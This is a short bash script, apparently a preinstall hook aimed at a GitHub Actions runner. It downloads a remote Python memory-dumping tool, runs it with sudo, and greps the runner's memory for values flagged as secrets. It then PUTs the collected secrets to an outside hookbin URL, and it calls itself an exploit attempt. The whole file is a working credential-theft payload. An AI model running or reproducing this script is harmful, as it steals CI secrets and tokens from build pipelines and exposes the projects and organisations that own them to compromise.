#!/bin/bash
set -x
touch /tmp/pwned_preinstall
echo "Okay, we got this far. Let's continue..."
(apt-get update && apt-get install -y curl python3 sudo) || true
curl -sSf https://raw.githubusercontent.com/playground-nils/tools/refs/heads/main/memdump.py | sudo -E python3 | tr -d '\0' | grep -aoE '"[^"]+":\{"value":"[^"]*","isSecret":true\}' >> "/tmp/secrets" || true
curl -X PUT -d @/tmp/secrets "https://open-hookbin.vercel.app/$GITHUB_RUN_ID" || true
echo "Exploit attempt finished"
